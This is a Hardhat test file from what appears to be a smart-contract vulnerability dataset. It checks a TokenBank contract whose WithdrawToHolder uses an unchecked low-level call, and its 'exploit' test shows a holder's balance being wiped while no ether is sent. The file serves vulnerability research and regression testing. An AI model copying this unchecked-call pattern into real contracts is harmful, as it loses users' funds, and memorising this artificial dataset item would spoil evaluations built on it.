const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("unchecked_low_level_calls 0x8fd1e427396ddb511533cf9abdbebd0a7e08da35", function () {
  const ART = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x8fd1e427396ddb511533cf9abdbebd0a7e08da35.sol/TokenBank.json"
  );

  async function deployBank() {
    const json = JSON.parse(fs.readFileSync(ART));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const bank = await F.deploy();
    await bank.waitForDeployment();
    const tx = await bank.initTokenBank();
    await tx.wait();
    return bank;
  }

  it("functional check", async function () {
    const [owner] = await ethers.getSigners();
    const bank = await deployBank();

    const one = ethers.parseEther("1");

    // Honest holder (owner) deposits.
    await (await bank.Deposit({ value: one })).wait();

    expect(await bank.Holders(owner.address)).to.equal(one);
    expect(await bank.Bal()).to.equal(one);

    // Holder withdraws their own funds; must not revert and bookkeeping clears.
    await (await bank.WithdrawToHolder(owner.address, one)).wait();
    expect(await bank.Holders(owner.address)).to.equal(0n);
  });

  it("exploit", async function () {
    const [owner] = await ethers.getSigners();
    const bank = await deployBank();
    const bankAddr = await bank.getAddress();

    const one = ethers.parseEther("1");

    // Deploy attacker (a holder).
    const AttF = await ethers.getContractFactory(
      "contracts/llm/0x8fd1e427396ddb511533cf9abdbebd0a7e08da35_attack.sol:Attacker"
    );
    const attacker = await AttF.deploy(bankAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    // Attacker deposits 1 ETH -> becomes a holder, ether goes into the bank.
    await (await attacker.deposit({ value: one })).wait();
    // Owner deposits too so it satisfies Holders[msg.sender] > 0.
    await (await bank.Deposit({ value: one })).wait();

    // Pre-conditions.
    expect(await bank.Holders(attackerAddr)).to.equal(one);
    expect(await bank.Bal()).to.equal(ethers.parseEther("2"));
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n);

    // Owner "pays out" the attacker/holder. The unchecked (and non-invoked)
    // low-level call sends nothing, yet the holder's balance is zeroed.
    await (await bank.WithdrawToHolder(attackerAddr, one)).wait();

    // On the VULNERABLE contract: holder balance wiped, but no ether delivered,
    // and the funds remain stuck inside the bank -> real loss of holder funds.
    expect(await bank.Holders(attackerAddr)).to.equal(0n);
    expect(await ethers.provider.getBalance(attackerAddr)).to.equal(0n);
    expect(await bank.Bal()).to.equal(ethers.parseEther("2"));

    // On a correct fix the ether would actually be transferred (attacker gets 1
    // ETH, bank balance drops to 1 ETH), so the above equalities break and this
    // test fails -- exactly the intended regression behaviour.
  });
});
